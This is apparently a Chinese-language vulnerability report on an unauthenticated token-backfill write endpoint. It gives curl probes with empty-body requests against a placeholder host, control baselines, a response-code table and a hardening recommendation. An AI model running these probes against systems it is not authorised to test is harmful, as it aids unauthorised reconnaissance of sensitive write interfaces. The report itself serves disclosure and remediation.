# 兑换任务交付令牌回填接口零鉴权（匿名可达写面）

## 结论一句话

`POST /api/redeem/tasks/access-tokens` 在零账号、零 Cookie、零 Authorization 下，**空体 `{}` 即可穿过 `/api/redeem/*` 前缀鉴权过滤器直达 controller 参数校验层**（返回业务码 `10001`，而非过滤器信封 `401/10002`）。该端点语义为批量提交 `items[].task_id` + `items[].access_token` 回填兑换任务的交付令牌，属交付链写操作。

## 前置条件

- 目标公网可达；实测栈：Caddy 反代 → Spring Boot（HTTP/2）。
- **零账号 / 零 Cookie / 零 Authorization / 零 API Key**。
- 必须 `curl --noproxy '*'` 直连：走代理会改变出口与响应特征（前置层改写、不同 IP 的风控），是本类判据最常见的假阴性来源。
- 串行间隔 ≥1.6s；**只发空体 `{}`**，不要构造非空 `items[]`（避免真实写入）。

## 请求与判据

```bash
H='https://<TARGET>'

# ① 路由存在性：OPTIONS 不被 401 过滤器拦，且拿到方法清单
curl -sS -k --noproxy '*' -X OPTIONS "$H/api/redeem/tasks/access-tokens" -i
# 期望：HTTP/2 200
#       allow: POST,GET,HEAD,OPTIONS
#       content-length: 0

# ② 主判据：空体穿过过滤器 → 进 controller 参数校验
curl -sS -k --noproxy '*' -X POST "$H/api/redeem/tasks/access-tokens" \
     -H 'Content-Type: application/json' -d '{}' \
     -w '\n[%{http_code} %{size_download}B]\n'
# 期望：HTTP/2 400
#       {"code":10001,"message":"items is required"}
#       [400 44B]
```

判据核心：**返回 400 + 业务错误码 10001 而不是 401 + 10002**，说明请求已经过了鉴权层。

## 对照基线（必须做，三组互斥）

只发一次 400 不能定论——统一拦截面具、WAF、全局异常处理器都可能伪造同形响应。用同前缀/受保护前缀做三组对照：

```bash
# A) 同前缀、随机末段 → 405（路由存在但方法不匹配，说明前缀被映射）
curl -sS -k --noproxy '*' -X POST "$H/api/redeem/tasks/zz9f3a-none-9f3a" \
     -H 'Content-Type: application/json' -d '{}' -w '\n[%{http_code} %{size_download}B]\n'
# 期望：405 55B {"code":10001,"message":"Request method not supported"}

# B) 随机首段 → 404（不存在的前缀走兜底）
curl -sS -k --noproxy '*' -X POST "$H/api/redeem/zz9f3a-none-9f3a" \
     -H 'Content-Type: application/json' -d '{}' -w '\n[%{http_code} %{size_download}B]\n'
# 期望：404 45B {"code":10004,"message":"Resource not found"}

# C) 受保护前缀 → 401 + 过滤器信封（证明该站确实存在鉴权过滤器）
curl -sS -k --noproxy '*' -X POST "$H/api/orders" \
     -H 'Content-Type: application/json' -d '{}' -w '\n[%{http_code} %{size_download}B]\n'
# 期望：401 72B {"code":10002,"message":"未登录或会话已过期，请重新登录"}
```

结论结构：**404 / 405 / 401 三者与目标端点的 400 互斥** ⇒ 400 不是统一面具，而是真实进入业务代码；而受保护前缀会 401 ⇒ 鉴权过滤器存在但未覆盖本路由。

> 备注：原始记录中 404 的 message 有一次被自动替换成 `Resoucommand execution validation not found`，其原意为 `Resource not found`；判据以 `code=10004` + 45B 为准。

## 历史流量佐证（非唯一证据）

同站历史快照（traffic id `1794394147-0586`）：`POST /api/redeem/tasks/access-tokens`，头 `Cookie: auth_token=`（空值）、`Content-Length: 2`、体 `{}` → `HTTP 400 {"code":10001,"message":"items is required"}`，与本轮实测逐字节一致 ⇒ 缺口不是偶发。

## 坑：GET 的 400 不是数据暴露

```bash
curl -sS -k --noproxy '*' "$H/api/redeem/tasks/access-tokens"
# 实际：400 48B {"code":10001,"message":"Invalid parameter: id"}
```

`Allow` 头里的 GET 来自 Spring 类级方法合并，GET 被解析成 `/api/redeem/tasks/{id}`（把字符串当 UUID 校验失败）。**不存在独立的 GET handler，不要把这个 400 当成「匿名读取 access-token 列表」**。只有 POST 是真实独立 handler。

## 响应码速查（该后端族）

| 状态 | 体积 | code | message | 含义 |
|---|---|---|---|---|
| 400 | 44B | 10001 | items is required | 到达本端点 controller，空体 |
| 400 | 48B | 10001 | Invalid parameter: id | 命中 `/tasks/{id}` 路径变量校验（GET 坑） |
| 401 | 72B | 10002 | 未登录或会话已过期，请重新登录 | 前缀鉴权过滤器拦截 |
| 404 | 45B | 10004 | Resource not found | 路由不存在兜底 |
| 405 | 55B | 10001 | Request method not supported | 路由存在、方法不匹配 |

## 失败时的常见原因

1. **走了代理**：响应被改写或出口变化 → 出现 401/403/超时，判据失效。加 `--noproxy '*'`。
2. **只测了一条 400 就下结论**：缺 404/405/401 三组对照，无法排除统一拦截面具。
3. **URL 形态不一致**：尾随斜杠、大小写、`/api/redeem/tasks/access-tokens/` 可能落到不同路由，产生 404/405。
4. **误把 OPTIONS 200 当证据充分**：部分框架对任意路径都回 200，必须结合 allow 头 + POST 业务码。
5. **把 GET 的 400 当数据泄露**：见上文「坑」。
6. **前置层自定义错误页**：判断依据看 `content-type: application/json` 且 code 属于该后端码族（10001/10002/10004），而非 Caddy/Cloudflare 的 HTML 页。

## 边界（如实）

- 本轮遵守「零写、不提交 access_token」，只发 `{}` 与非法结构，**未构造非空 `items[]`**，因此「非空提交能否真正写入/覆盖他人任务的 access_token」未实测。
- 亦未验证是否存在第二层 task 归属校验。
- 本条确认的是**「面向交付令牌回填的敏感写接口匿名可达且未挂鉴权」这一访问控制缺陷本身**，不含数据面影响证明。

## 加固视角

该 `/api/redeem/*` 前缀过滤器显然按路径白名单/前缀匹配发放通行，需将 `/api/redeem/tasks/access-tokens` 纳入鉴权并校验调用者对 `items[].task_id` 的归属。